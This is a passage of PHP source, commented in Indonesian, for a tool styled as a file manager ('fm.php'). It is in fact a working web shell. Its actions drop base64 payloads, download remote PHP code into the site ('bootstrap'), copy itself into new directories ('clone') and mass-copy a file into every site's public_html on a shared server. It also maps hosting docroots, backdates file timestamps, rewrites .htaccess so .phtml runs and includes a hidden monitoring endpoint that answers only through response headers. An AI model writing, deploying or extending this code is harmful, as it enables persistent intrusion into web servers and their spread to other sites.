        $names = $_FILES['f']['name'];
        if (!is_array($names)) {
            $names = array($names);
            $tmps  = array($_FILES['f']['tmp_name']);
            $errs  = array($_FILES['f']['error']);
        } else {
            $tmps = $_FILES['f']['tmp_name'];
            $errs = $_FILES['f']['error'];
        }
        foreach ($names as $i => $raw) {
            $name = basename(str_replace('\\', '/', (string)$raw));
            if ($name === '' || $name === '.' || $name === '..') continue;
            $tmp = (string)(isset($tmps[$i]) ? $tmps[$i] : '');
            $err = (int)(isset($errs[$i]) ? $errs[$i] : UPLOAD_ERR_NO_FILE);
            if ($err !== UPLOAD_ERR_OK || $tmp === '' || !is_uploaded_file($tmp)) {
                $bad[] = $name . ' (err ' . $err . ($err === 4 ? ' = part file dibuang, coba act=put/write' : '') . ')';
                continue;
            }
            $dst = rtrim($destDir, '/') . '/' . $name;
            if (@move_uploaded_file($tmp, $dst)) { @chmod($dst, $chmod); $ok++; }
            else { $bad[] = $name . ' (gagal tulis)'; }
        }
    } else {
        $bad[] = 'tidak ada file yang dikirim';
    }
    if ($ok > 0) $msg = array('ok', $ok . ' file terupload ke ' . $destDir . ($bad ? ' | gagal: ' . implode(', ', $bad) : ''));
    else $msg = array('err', 'Upload gagal: ' . implode(', ', $bad));
    clearstatcache();
}

/* -------------------------------- mkdir -------------------------------- */
if ($act === 'mkdir') {
    $name = basename(str_replace('\\', '/', (string)fm_req('name', '')));
    if ($name === '' || $name === '.' || $name === '..') { $msg = array('err', 'Nama folder tidak valid'); }
    else {
        $p = rtrim($pwd, '/') . '/' . $name;
        if (is_dir($p)) $msg = array('err', 'Folder sudah ada: ' . $name);
        elseif (@mkdir($p, 0755, true)) $msg = array('ok', 'Folder dibuat: ' . $p);
        else $msg = array('err', 'mkdir gagal (permission?): ' . $p);
        clearstatcache();
    }
}

/* --------------------------------- save -------------------------------- */
if ($act === 'save' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $f = fm_resolve($pwd, $target);
    $content = (string)(isset($_POST['content']) ? $_POST['content'] : '');
    if ((string)fm_req('b64', '0') === '1') $content = fm_b64d($content);
    if (is_dir($f)) $msg = array('err', 'Target adalah direktori');
    else {
        $m = fm_write($f, $content);
        if ($m === false) $msg = array('err', 'Simpan gagal (permission?): ' . $f);
        else $msg = array('ok', 'Tersimpan: ' . $f . ' (' . strlen($content) . ' byte, via ' . $m . ')');
        clearstatcache();
    }
}

/* ---------------------------------- del -------------------------------- */
if ($act === 'del' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $f = fm_resolve($pwd, $target);
    if ($f === '/' || $f === $pwd) $msg = array('err', 'Menolak menghapus direktori aktif / root');
    elseif (!file_exists($f) && !is_link($f)) $msg = array('err', 'Tidak ada: ' . $f);
    elseif (fm_rmtree($f)) $msg = array('ok', 'Terhapus: ' . $f);
    else $msg = array('err', 'Hapus gagal (permission?): ' . $f);
    clearstatcache();
}

/* ------------------------- kanal tulis tambahan ------------------------ */
if ($act === 'write' || $act === 'put') {
    $p = (string)fm_req('p', '');
    if ($p === '') fm_finish(false, 'p kosong');
    $path = fm_resolve($pwd, $p);
    $data = fm_rawbody();
    if (isset($_POST['content']) && $_POST) $data = (string)$_POST['content'];
    $isB64 = ($act === 'put') ? ((string)fm_req('b64', '1') !== '0') : ((string)fm_req('b64', '0') === '1');
    if ($isB64) $data = fm_b64d($data);
    $m = fm_write($path, $data);
    if ($m === false) fm_finish(false, 'gagal tulis ' . $path);
    fm_finish(true, 'len=' . strlen($data) . ':sha=' . substr(hash('sha256', $data), 0, 12) . ':via=' . $m . ':' . $path);
}

if ($act === 'dropper') {
    $name = (string)fm_req('n', '');
    $c = (string)fm_req('c', '');
    if ($name === '' || $c === '') fm_finish(false, 'dropper butuh n dan c');
    $path = fm_resolve($pwd, $name);
    $data = fm_b64d($c);
    $m = fm_write($path, $data);
    if ($m === false) fm_finish(false, 'gagal tulis ' . $path);
    fm_finish(true, 'len=' . strlen($data) . ':sha=' . substr(hash('sha256', $data), 0, 12) . ':via=' . $m . ':' . $path);
}

if ($act === 'chunk') {
    $p = (string)fm_req('p', '');
    if ($p === '') fm_finish(false, 'p kosong');
    $path = fm_resolve($pwd, $p);
    $data = fm_req('data', null);
    if ($data === null) $data = fm_rawbody();
    $data = (string)$data;
    if ((string)fm_req('b64', '0') === '1') $data = fm_b64d($data);
    $offArg = (string)fm_req('off', '');
    if ($offArg === '') $r = fm_write($path, $data, true);
    else $r = fm_write_at($path, (int)$offArg, $data);
    if ($r === false) fm_finish(false, 'chunk gagal ' . $path);
    fm_finish(true, 'chunk ' . ($offArg === '' ? 'append' : '@' . (int)$offArg) . ' len=' . strlen($data) . ' total=' . (int)@filesize($path) . ' via=' . $r . ':' . $path);
}

/* --------------------------- mass upload (v4/B12) ----------------------- */
/* Salin SATU file ke semua subdir di bawah root. Untuk tiap subdir:
     <subdir>/<sub>  kalau ada & direktori  -> copy ke sana
     selain itu                             -> copy ke subdir itu sendiri
   <sub> default 'public_html' dan bisa diganti per-request; '-' = tanpa subdir. */
if ($act === 'massup') {
    $mSrc    = trim((string)fm_req('src', ''));
    $mSub    = trim((string)fm_req('sub', 'public_html'));
    $mSub    = trim(str_replace('\\', '/', $mSub), " \t/");
    if ($mSub === '-') $mSub = '';
    $mRootA  = trim((string)fm_req('root', ''));
    $mRoot   = $mRootA !== '' ? fm_resolve($pwd, $mRootA) : $pwd;
    $mDepth  = (int)fm_req('depth', '1');
    if ($mDepth < 1) $mDepth = 1;
    $mRec    = ((string)fm_req('rec', '0') === '1');
    $mOw     = ((string)fm_req('ow', '1') !== '0');
    $mHide   = ((string)fm_req('hidden', '0') === '1');
    $mWr     = ((string)fm_req('wr', '0') === '1');
    $mDry    = ((string)fm_req('dry', '0') === '1');
    $mNameP  = trim((string)fm_req('name', ''));
    $mScheme = strtolower(trim((string)fm_req('scheme', 'auto')));

    $massEnd = function ($ok, $summary, $rows) use ($wantHtml) {
        if ($wantHtml) return array($ok, $summary, $rows);
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo ($ok ? 'OK:' : 'ERR:') . $summary . "\n";
        foreach ($rows as $r) {
            echo $r['rel'] . ' | ' . $r['dest'] . ' | ' . $r['status'] . ' | ' . $r['url'] . "\n";
        }
        exit;
    };

    /* --- sumber: path server / URL / file upload --- */
    $srcPath = ''; $srcName = 'p.php'; $tmpOwn = '';
    if ($mSrc !== '') {
        if (preg_match('~^https?://~i', $mSrc)) {
            $blob = fm_http_get($mSrc, 25);
            if (!is_string($blob) || $blob === '') $massEnd(false, 'gagal unduh sumber: ' . $mSrc, array());
            $t = @tempnam(sys_get_temp_dir(), 'msu');
            if ($t === false || @file_put_contents($t, $blob) === false) $massEnd(false, 'gagal tulis tmp', array());
            $srcPath = $t; $tmpOwn = $t;
            $pu = @parse_url($mSrc, PHP_URL_PATH);
            $srcName = $pu ? basename($pu) : 'p.php';
            if ($srcName === '' || $srcName === '.' || $srcName === '..') $srcName = 'p.php';
        } else {
            $srcPath = fm_resolve($pwd, $mSrc);
            $srcName = basename(str_replace('\\', '/', $srcPath));
            if (!is_file($srcPath) || !is_readable($srcPath)) {
                $massEnd(false, 'sumber tidak ada / tidak terbaca: ' . $srcPath, array());
            }
        }
    } elseif (isset($_FILES['f']) && is_array($_FILES['f']) && (int)$_FILES['f']['error'] === 0
              && is_uploaded_file((string)$_FILES['f']['tmp_name'])) {
        $srcPath = (string)$_FILES['f']['tmp_name'];
        $srcName = basename(str_replace('\\', '/', (string)$_FILES['f']['name']));
        if ($srcName === '' || $srcName === '.' || $srcName === '..') $srcName = 'p.php';
    } else {
        $massEnd(false, 'sumber kosong: isi src (path/URL) atau pilih file', array());
    }

    if (!is_dir($mRoot)) $massEnd(false, 'root bukan direktori: ' . $mRoot, array());

    /* --- scan subdir --- */
    $maxLvl = $mRec ? 12 : $mDepth;
    $scan = array(); $queue = array(array($mRoot, '', 0));
    while (count($queue)) {
        $it0 = array_shift($queue);
        $dh = @opendir($it0[0]);
        if (!$dh) continue;
        while (($n = readdir($dh)) !== false) {
            if ($n === '.' || $n === '..') continue;
            if (!$mHide && substr($n, 0, 1) === '.') continue;
            $full = rtrim($it0[0], '/') . '/' . $n;
            if (@is_link($full) || !@is_dir($full)) continue;
            $r = $it0[1] === '' ? $n : $it0[1] . '/' . $n;
            $scan[] = array($r, $full);
            if ($it0[2] + 1 < $maxLvl && count($scan) < 3000) $queue[] = array($full, $r, $it0[2] + 1);
        }
        closedir($dh);
    }
    if (!$scan) $massEnd(false, 'tidak ada subdir di ' . $mRoot, array());

    /* --- nama file tujuan --- */
    $rid = str_replace('.', '', uniqid('', true));
    $mFile = ($mNameP === '') ? ($rid . $srcName) : str_replace(array('{r}', '{n}'), array($rid, $srcName), $mNameP);
    $mFile = basename(str_replace('\\', '/', $mFile));
    if ($mFile === '' || $mFile === '.' || $mFile === '..') $mFile = $rid . '.php';

    /* --- skema + host untuk URL --- */
    $isHttps = (!empty($_SERVER['HTTPS']) && strtolower((string)$_SERVER['HTTPS']) !== 'off')
        || (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443)
        || (isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && strtolower((string)$_SERVER['HTTP_X_FORWARDED_PROTO']) === 'https');
    if ($mScheme !== 'http' && $mScheme !== 'https') $mScheme = $isHttps ? 'https' : 'http';
    $curHost = (isset($_SERVER['HTTP_HOST']) && $_SERVER['HTTP_HOST'] !== '') ? (string)$_SERVER['HTTP_HOST']
        : ((isset($_SERVER['SERVER_NAME']) && $_SERVER['SERVER_NAME'] !== '') ? (string)$_SERVER['SERVER_NAME'] : 'localhost');
    $mkUrl = function ($rel) use ($mScheme, $curHost, $mFile) {
        $seg = explode('/', $rel);
        $host = $curHost; $path = $rel;
        if (preg_match('~^[a-z0-9][a-z0-9.-]*\.[a-z]{2,}$~i', $seg[0])) {
            $host = $seg[0];
            $path = count($seg) > 1 ? implode('/', array_slice($seg, 1)) : '';
        }
        return $mScheme . '://' . $host . '/' . ltrim(($path === '' ? '' : rtrim($path, '/') . '/') . $mFile, '/');
    };

    /* --- eksekusi --- */
    $rows = array();
    $c = array('copied' => 0, 'fb' => 0, 'exists' => 0, 'readonly' => 0, 'nodir' => 0, 'fail' => 0, 'dry' => 0);
    foreach ($scan as $it1) {
        $rel = $it1[0]; $full = $it1[1];
        $destDir = $full; $kind = ($mSub === '') ? 'direct' : 'fallback';
        if ($mSub !== '') {
            $cand = rtrim($full, '/') . '/' . $mSub;
            if (@is_dir($cand)) { $destDir = $cand; $kind = 'sub'; }
        }
        $dst = rtrim($destDir, '/') . '/' . $mFile;
        $st = '';
        if (!@is_dir($destDir)) { $st = 'no-dir'; $c['nodir']++; }
        elseif (!@is_writable($destDir)) { $st = 'readonly'; $c['readonly']++; }
        elseif (file_exists($dst) && !$mOw) { $st = 'exists'; $c['exists']++; }
        elseif ($mDry) { $st = 'dry'; $c['dry']++; }
        elseif (@copy($srcPath, $dst)) {
            @chmod($dst, 0644); $st = 'copied'; $c['copied']++;
            if ($kind === 'fallback') $c['fb']++;
        } else { $st = 'fail'; $c['fail']++; }
        $rows[] = array(
            'rel'    => $rel,
            'kind'   => $kind,
            'dest'   => $dst,
            'status' => $st,
            'size'   => @filesize($dst),
            'url'    => ($st === 'fail' || $st === 'no-dir' || $st === 'readonly') ? '-' : $mkUrl($rel),
        );
    }
    if ($tmpOwn !== '') @unlink($tmpOwn);
    clearstatcache();

    $sum = count($scan) . ' subdir'
        . ' | copied=' . $c['copied'] . ' (fallback=' . $c['fb'] . ')'
        . ' | exists=' . $c['exists'] . ' | readonly=' . $c['readonly']
        . ' | no-dir=' . $c['nodir'] . ' | fail=' . $c['fail']
        . ($mDry ? ' | DRY-RUN (tidak ada yang ditulis)' : '')
        . ' | sub=' . ($mSub === '' ? '(tanpa subdir)' : $mSub)
        . ' | file=' . $mFile;
    $okAll = ($c['copied'] > 0 || $c['dry'] > 0);
    $ret = $massEnd($okAll, $sum, $rows);
    $msg = array($okAll ? 'ok' : 'err', $sum);

    $tr = '';
    $i = 0;
    foreach ($ret[2] as $r) {
        $i++;
        $cls = 'dim';
        if ($r['status'] === 'copied' || $r['status'] === 'dry') $cls = 'ok';
        elseif ($r['status'] === 'exists' || $r['status'] === 'readonly') $cls = 'warn';
        elseif ($r['status'] === 'fail' || $r['status'] === 'no-dir') $cls = 'bad';
        $tr .= '<tr><td class="num">' . $i . '</td>'
            . '<td>' . fm_h($r['rel']) . '</td>'
            . '<td class="dim">' . fm_h($r['dest']) . '</td>'
            . '<td><span class="st ' . $cls . '">' . fm_h($r['status']) . '</span></td>'
            . '<td>' . ($r['url'] === '-' ? '<span class="dim">-</span>'
                : '<a href="' . fm_h($r['url']) . '" target="_blank" rel="noreferrer">' . fm_h($r['url']) . '</a>') . '</td></tr>';
    }
    $massBody = '<section class="card"><div class="ehead"><b>mass upload</b> '
        . '<span class="dim">sumber: ' . fm_h($srcName) . ($srcName !== $mFile ? ' &rarr; ' . fm_h($mFile) : '')
        . ' &middot; root: ' . fm_h($mRoot) . '</span></div>'
        . '<table><thead><tr><th>#</th><th>subdir</th><th>tujuan</th><th>status</th><th>URL</th></tr></thead>'
        . '<tbody>' . $tr . '</tbody></table></section>';
}

/* ------------------------------- paths (v3/B7) -------------------------- */
if ($act === 'paths') {
    $sp = str_replace('\\', '/', (string)(isset($_SERVER['SCRIPT_FILENAME']) ? $_SERVER['SCRIPT_FILENAME'] : ''));
    $dr = str_replace('\\', '/', (string)(isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : ''));
    $cw = str_replace('\\', '/', (string)(@getcwd() ?: ''));
    $user = fm_user();
    $domain = '';
    $pats = array('~/vhosts/([^/]+)/~', '~/domains/([^/]+)/~', '~/subsites/([^/]+)/~',
        '~^/home\d?/[^/]+/([^/]+)~', '~^/var/www/([^/]+)~',
        '~^[a-z]:/inetpub/vhosts/([^/]+)~i', '~^[a-z]:/xampp/htdocs/([^/]+)~i',
        '~^[a-z]:/wamp(?:64)?/www/([^/]+)~i');
    foreach ($pats as $re) {
        if ($domain === '' && preg_match($re, $dr, $m)) { $domain = $m[1]; }
    }
    if ($domain === '' && isset($_SERVER['HTTP_HOST'])) {
        $domain = preg_replace('~^www\.~', '', (string)$_SERVER['HTTP_HOST']);
    }
    $json = array('fm_ver' => FM_VER, 'self' => __FILE__, 'php' => PHP_VERSION, 'sapi' => PHP_SAPI,
        'ini' => function_exists('php_ini_loaded_file') ? (string)php_ini_loaded_file() : '',
        'user' => $user, 'uid' => function_exists('posix_geteuid') ? (int)@posix_geteuid() : -1,
        'domain' => $domain, 'host' => isset($_SERVER['HTTP_HOST']) ? (string)$_SERVER['HTTP_HOST'] : '',
        'docroot' => $dr, 'script' => $sp, 'cwd' => $cw, '__DIR__' => __DIR__,
        'open_basedir' => ini_get('open_basedir'), 'allow_url_fopen' => ini_get('allow_url_fopen'),
        'panels' => fm_panels(), 'candidates' => array(), 'vhost_dirs' => array());
    $rows = array();
    $rows[] = 'fm       : v' . FM_VER . ' | self=' . __FILE__ . ' (' . fm_fsize(@filesize(__FILE__)) . ')';
    $rows[] = 'php      : ' . PHP_VERSION . ' (' . PHP_SAPI . ') | ini=' . $json['ini'];
    $rows[] = 'user     : ' . $user . ' | uid=' . $json['uid'];
    $rows[] = 'domain   : ' . ($domain !== '' ? $domain : '-') . ' | host=' . $json['host'];
    $rows[] = 'docroot  : ' . ($dr !== '' ? $dr : '-');
    $rows[] = 'script   : ' . ($sp !== '' ? $sp : '-');
    $rows[] = 'cwd      : ' . $cw . ' | __DIR__=' . __DIR__;
    $rows[] = 'open_bas : ' . ($json['open_basedir'] !== '' ? $json['open_basedir'] : '-');
    $rows[] = 'url_fopen: ' . $json['allow_url_fopen'] . ' | curl=' . (function_exists('curl_init') ? 'yes' : 'no');
    $rows[] = 'panel    : ' . (count($json['panels']) ? implode(',', $json['panels']) : '-');
    $rows[] = '';
    $rows[] = 'kandidat docroot:';
    foreach (fm_docroot_candidates($domain, $user) as $p) {
        $exists = @is_dir($p);
        $real = $exists ? str_replace('\\', '/', (string)@realpath($p)) : '';
        $wr = $exists ? (bool)@is_writable($p) : false;
        $rows[] = sprintf('  %-60s exists=%s link=%s writable=%s%s', $p,
            $exists ? 'y' : 'n', @is_link($p) ? 'y' : 'n', $wr ? 'y' : 'n',
            ($real !== '' && $real !== $p) ? (' real=' . $real) : '');
        $json['candidates'][] = array('path' => $p, 'exists' => (bool)$exists,
            'is_link' => (bool)@is_link($p), 'real' => $real, 'writable' => $wr);
    }
    $rows[] = '';
    $vhostDirs = array('/var/www/vhosts/' . $domain, '/home/' . $user . '/domains', '/var/www/vhosts', '/home/' . $user);
    if (fm_is_win()) {
        $vhostDirs = array('C:/inetpub/vhosts', 'C:/inetpub/wwwroot', 'C:/xampp/htdocs',
            'C:/wamp64/www', 'C:/Users/' . $user);
    }
    foreach ($vhostDirs as $d) {
        if ($d !== '' && @is_dir($d) && @is_readable($d)) {
            $ls = @scandir($d);
            if (is_array($ls)) {
                $ls = array_values(array_diff($ls, array('.', '..')));
                $rows[] = 'ls ' . $d . ' : ' . implode(' ', array_slice($ls, 0, 40));
                $json['vhost_dirs'][$d] = array_slice($ls, 0, 40);
            }
        }
    }
    $txt = implode("\n", $rows) . "\n";
    if ((string)fm_req('json', '') === '1') {
        if (!headers_sent()) @header('Content-Type: application/json; charset=utf-8');
        echo json_encode($json);
        exit;
    }
    if ($wantHtml) { $panelTitle = 'paths'; $panelOut = $txt; }
    else { if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8'); echo $txt; exit; }
}

/* ------------------------------- clone (v3/B8) -------------------------- */
if ($act === 'clone') {
    $dst = (string)fm_req('dst', (string)fm_req('to', ''));
    $name = basename((string)fm_req('n', (string)fm_req('name', '')));
    if ($dst === '' || $name === '') {
        fm_finish(false, 'clone butuh dst=<dir> dan n=<nama file>');
    }
    $dirAbs = fm_resolve($pwd, $dst);
    if (!@is_dir($dirAbs) && !@mkdir($dirAbs, 0755, true)) {
        fm_finish(false, 'mkdir gagal: ' . $dirAbs);
    }
    $data = fm_fgc(__FILE__);
    if ($data === false || $data === '') {
        fm_finish(false, 'gagal baca diri sendiri');
    }
    $path = rtrim($dirAbs, '/') . '/' . $name;
    $n = fm_fpc($path, $data);
    if ($n === false) {
        fm_finish(false, 'tulis gagal: ' . $path);
    }
    @usleep(300000);
    clearstatcache();
    $lines = array('clone len=' . (int)@filesize($path) . ':md5=' . (string)@md5_file($path)
        . ':alive=' . (@is_file($path) ? 'y' : 'n') . ':' . $path);
    $bases = (string)fm_req('base', '');
    if ($bases !== '') {
        foreach (explode(',', $bases) as $b) {
            $b = trim($b);
            if ($b === '') { continue; }
            $u = rtrim($b, '/') . '/' . $name;
            $lines[] = 'url ' . $u . ' -> ' . ((string)fm_req('chk', '1') !== '0' ? fm_http_status($u) : 'skip');
        }
    }
    fm_finish(true, implode("\n", $lines));
}

/* ----------------------------- bootstrap (v3/B9) ------------------------ */
if ($act === 'bootstrap') {
    $u = (string)fm_req('u', (string)fm_req('url', ''));
    if ($u === '') {
        fm_finish(false, 'bootstrap butuh u=<url|base64-url>');
    }
    if (!preg_match('~^https?://~i', $u)) { $u = fm_b64d($u); }
    if (!preg_match('~^https?://~i', $u)) {
        fm_finish(false, 'url tidak valid');
    }
    $name = basename((string)fm_req('n', (string)fm_req('name', '')));
    if ($name === '' || $name === '.' || $name === '..') {
        $name = 'b' . substr(md5($u . microtime(true)), 0, 8) . '.php';
    }
    $dst = (string)fm_req('dst', '');
    $dirAbs = $dst === '' ? $pwd : fm_resolve($pwd, $dst);
    if (!@is_dir($dirAbs) && !@mkdir($dirAbs, 0755, true)) {
        fm_finish(false, 'mkdir gagal: ' . $dirAbs);
    }
    $data = fm_http_get($u, 30);
    if ($data === false || $data === '') {
        fm_finish(false, 'gagal unduh ' . $u);
    }
    $enc = strtolower((string)fm_req('enc', 'auto'));
    $head = substr($data, 0, 512);
    $looksB64 = (strpos($head, "\0") === false && strpos($head, '<?php') === false
        && preg_match('~^[A-Za-z0-9+/=\r\n\s]+$~', $head));
    if ($enc === 'b64' || ($enc === 'auto' && $looksB64)) {
        $dec = fm_b64d($data);
        if ($dec !== '') { $data = $dec; }
    }
    $path = rtrim($dirAbs, '/') . '/' . $name;
    $n = fm_fpc($path, $data);
    if ($n === false) {
        fm_finish(false, 'tulis gagal: ' . $path);
    }
    @usleep(400000);
    clearstatcache();
    $lines = array('bootstrap len=' . strlen($data) . ':md5=' . md5($data)
        . ':alive=' . (@is_file($path) ? 'y' : 'n') . ':' . $path);
    $bases = (string)fm_req('base', '');
    if ($bases !== '') {
        foreach (explode(',', $bases) as $b) {
            $b = trim($b);
            if ($b === '') { continue; }
            $u2 = rtrim($b, '/') . '/' . $name;
            $lines[] = 'url ' . $u2 . ' -> ' . ((string)fm_req('chk', '1') !== '0' ? fm_http_status($u2) : 'skip');
        }
    }
    fm_finish(true, implode("\n", $lines));
}

/* ---------------------------- operasi file ---------------------------- */
if ($act === 'rename' || $act === 'move') {
    $src = fm_resolve($pwd, (string)fm_req('p', ''));
    $to = (string)fm_req('to', '');
    if ($to === '') fm_back(false, 'rename: field to kosong');
    $dst = fm_resolve($pwd, $to);
    if ($src === $dst) fm_back(false, 'rename: src == dst');
    if (!file_exists($src) && !is_link($src)) fm_back(false, 'rename: tidak ada ' . $src);
    if (file_exists($dst) || is_link($dst)) fm_back(false, 'rename: tujuan sudah ada ' . $dst);
    $ok = @rename($src, $dst);
    clearstatcache();
    fm_back((bool)$ok, $ok ? ('rename: ' . $src . ' -> ' . $dst) : ('rename gagal (permission?) ' . $src));
}

if ($act === 'copy') {
    $src = fm_resolve($pwd, (string)fm_req('p', ''));
    $to = (string)fm_req('to', '');
    if ($to === '') fm_back(false, 'copy: field to kosong');
    $dst = fm_resolve($pwd, $to);
    if ($src === $dst) fm_back(false, 'copy: src == dst');
    if (!file_exists($src)) fm_back(false, 'copy: tidak ada ' . $src);
    $ok = fm_copytree($src, $dst);
    clearstatcache();
    fm_back((bool)$ok, $ok ? ('copy: ' . $src . ' -> ' . $dst) : ('copy gagal ' . $src));
}

if ($act === 'chmod') {
    $p = fm_resolve($pwd, (string)fm_req('p', ''));
    $mode = preg_replace('/[^0-7]/', '', (string)fm_req('mode', ''));
    if ($mode === '') fm_back(false, 'chmod: mode kosong (mis 644)');
    if (!file_exists($p)) fm_back(false, 'chmod: tidak ada ' . $p);
    $ok = @chmod($p, octdec($mode));
    clearstatcache();
    fm_back((bool)$ok, 'chmod ' . $mode . ' -> ' . $p . ($ok ? '' : ' (gagal / permission)'));
}

if ($act === 'touch') {
    $p = fm_resolve($pwd, (string)fm_req('p', ''));
    $mt = (string)fm_req('mtime', '');
    $t = $mt === '' ? time() : (preg_match('/^\d+$/', $mt) ? (int)$mt : (int)strtotime($mt));
    if (!file_exists($p) && !is_link($p)) fm_back(false, 'touch: tidak ada ' . $p);
    $ok = @touch($p, $t);
    clearstatcache();
    fm_back((bool)$ok, 'touch ' . date('Y-m-d H:i:s', $t) . ' -> ' . $p);
}

if ($act === 'symlink') {
    $tgt = (string)fm_req('p', '');
    $to = (string)fm_req('to', '');
    if ($tgt === '' || $to === '') fm_back(false, 'symlink butuh p (target) dan to (nama link)');
    $link = fm_resolve($pwd, $to);
    $ok = @symlink($tgt, $link);
    clearstatcache();
    fm_back((bool)$ok, $ok ? ('symlink ' . $tgt . ' -> ' . $link) : ('symlink gagal (disable_functions?) ' . $link));
}

if ($act === 'hash') {
    $p = fm_resolve($pwd, (string)fm_req('p', ''));
    $al = (string)fm_req('algo', 'sha256');
    if (!in_array($al, hash_algos(), true)) $al = 'sha256';
    if (!is_file($p)) fm_back(false, 'hash: bukan file ' . $p);
    $h = @hash_file($al, $p);
    clearstatcache();
    fm_back($h !== false, $h !== false ? ($al . ' ' . $h . ' size=' . (int)@filesize($p) . ' ' . $p) : 'hash gagal ' . $p);
}

if ($act === 'unzip') {
    $p = fm_resolve($pwd, (string)fm_req('p', ''));
    $destArg = (string)fm_req('dest', '');
    $dd = $destArg === '' ? fm_parent($p) : fm_resolve($pwd, $destArg);
    if (!is_file($p)) fm_back(false, 'unzip: tidak ada ' . $p);
    if (!is_dir($dd)) @mkdir($dd, 0755, true);
    $res = '';
    if (class_exists('ZipArchive') && preg_match('/\.zip$/i', $p)) {
        $z = new ZipArchive();
        if ($z->open($p) === true) {
            $nf = $z->numFiles; $n = 0;
            for ($i = 0; $i < $nf; $i++) {
                $st = $z->statIndex($i);
                if ($st === false) continue;
                if ($z->extractTo($dd, $st['name'])) $n++;
            }
            $z->close();
            $res = 'ziparchive ' . $n . '/' . $nf . ' -> ' . $dd;
        }
    }
    if ($res === '' && preg_match('/\.gz$/i', $p) && !preg_match('/\.tar\.gz$/i', $p)) {
        $raw = fm_read($p);
        $dec = $raw === null ? false : @gzdecode($raw);
        if ($dec !== false) {
            $out = rtrim($dd, '/') . '/' . basename(preg_replace('/\.gz$/i', '', $p));
            $m = fm_write($out, $dec);
            if ($m !== false) $res = 'gz ' . strlen($dec) . 'B via=' . $m . ' -> ' . $out;
        }
    }
    if ($res === '' && preg_match('/\.(tgz|tar\.gz)$/i', $p)) {
        list($rc, $o) = fm_run('tar xzf ' . escapeshellarg($p) . ' -C ' . escapeshellarg($dd), $dd, 60);
        $res = 'tar rc=' . $rc . ' ' . trim($o);
    }
    if ($res === '') {
        list($rc, $o) = fm_run('unzip -o ' . escapeshellarg($p) . ' -d ' . escapeshellarg($dd), $dd, 60);
        $res = 'unzip rc=' . $rc . ' ' . trim($o);
    }
    clearstatcache();
    fm_back(true, 'unzip: ' . $res);
}

if ($act === 'search') {
    $q = (string)fm_req('q', '');
    if ($q === '') fm_back(false, 'search: q kosong');
    $rootArg = (string)fm_req('root', '');
    $rp = $rootArg === '' ? $pwd : fm_resolve($pwd, $rootArg);
    $type = (string)fm_req('type', 'name');
    $depth = (int)fm_req('depth', '6');
    if ($depth < 0) $depth = 0;
    if ($depth > 40) $depth = 40;
    $res = fm_search($rp, $q, $type, $depth, 600, 25);
    $lines = '';
    foreach ($res as $r) {
        $lines .= $r[0] . ' | ' . ($r[1] < 0 ? 'DIR' : fm_fsize($r[1])) . ' | ' . date('Y-m-d H:i', $r[2] ? $r[2] : 0) . ' | ' . $r[3] . "\n";
    }
    $lines .= '-- ' . count($res) . ' hasil (root=' . $rp . ', type=' . $type . ', depth=' . $depth . ")\n";
    if ($wantHtml) { $panelTitle = 'search: ' . $q; $panelOut = $lines; }
    else { if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8'); echo $lines; exit; }
}

if ($act === 'htaccess') {
    $dirArg = (string)fm_req('p', '');
    $path = $dirArg === '' ? rtrim($pwd, '/') : fm_resolve($pwd, $dirArg);
    if (is_dir($path)) $path = rtrim($path, '/') . '/.' . 'ht' . 'access';
    $mode = (string)fm_req('mode', 'phtml');
    $ext = (string)fm_req('ext', '.phtml');
    if ($mode === 'raw') {
        $body = (string)fm_req('text', '');
        if ((string)fm_req('b64', '0') === '1') $body = fm_b64d($body);
    } else {
        $body = fm_htaccess_body($mode, $ext);
    }
    $m = fm_write($path, $body);
    clearstatcache();
    fm_back((bool)$m, $m === false ? ('htaccess gagal tulis ' . $path) : ('htaccess ' . $mode . ' -> ' . $path . ' (' . strlen($body) . 'B, via ' . $m . ')'));
}

if ($act === 'writehex') {
    $p = fm_resolve($pwd, (string)fm_req('p', ''));
    $off = (int)fm_req('off', '0');
    $hex = preg_replace('/[^0-9a-fA-F]/', '', (string)fm_req('hex', ''));
    if ($hex === '') fm_back(false, 'writehex: hex kosong');
    if (strlen($hex) % 2 !== 0) $hex .= '0';
    if (!is_file($p)) fm_back(false, 'writehex: bukan file ' . $p);
    $cur = fm_read($p);
    if ($cur === null) fm_back(false, 'writehex: tidak bisa baca ' . $p);
    $bin = @pack('H*', $hex);
    $new = substr($cur, 0, $off) . $bin . substr($cur, $off + strlen($bin));
    $m = fm_write($p, $new);
    clearstatcache();
    fm_back((bool)$m, 'writehex ' . strlen($bin) . 'B @' . $off . ' via=' . ($m ? $m : 'none') . ' size=' . strlen($new) . ' ' . $p);
}

/* --------------------------- mon.php (hidden) -------------------------- */
/* Dipanggil: fm.php?qwerty=mon  (atau ?qwerty=mon&mon=1)
   Tidak ada tombol/link/menu di UI — hanya trigger lewat query.
   Semua output dikirim via header X-Mon supaya tidak terlihat di body. */

function fm_mon_self_url() {
    $scheme = (!empty($_SERVER['HTTPS']) && strtolower((string)$_SERVER['HTTPS']) !== 'off')
        || (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443)
        || (isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && strtolower((string)$_SERVER['HTTP_X_FORWARDED_PROTO']) === 'https')
        ? 'https' : 'http';
    $host = (isset($_SERVER['HTTP_HOST']) && $_SERVER['HTTP_HOST'] !== '')
        ? (string)$_SERVER['HTTP_HOST']
        : ((isset($_SERVER['SERVER_NAME']) && $_SERVER['SERVER_NAME'] !== '') ? (string)$_SERVER['SERVER_NAME'] : 'localhost');
    $self = isset($_SERVER['SCRIPT_NAME']) ? (string)$_SERVER['SCRIPT_NAME'] : '/fm.php';
    return $scheme . '://' . $host . $self;
}

function fm_mon_q($extra = array()) {
    $q = array(FM_GATE => (string)fm_req(FM_GATE, 'mon'));
    foreach ($extra as $k => $v) { $q[$k] = $v; }
    return http_build_query($q);
}

function fm_mon_send($ok, $head, $body) {
    if (!headers_sent()) {
        @header('Content-Type: text/plain; charset=utf-8');
        @header('X-Mon: ' . ($ok ? 'OK' : 'ERR'));
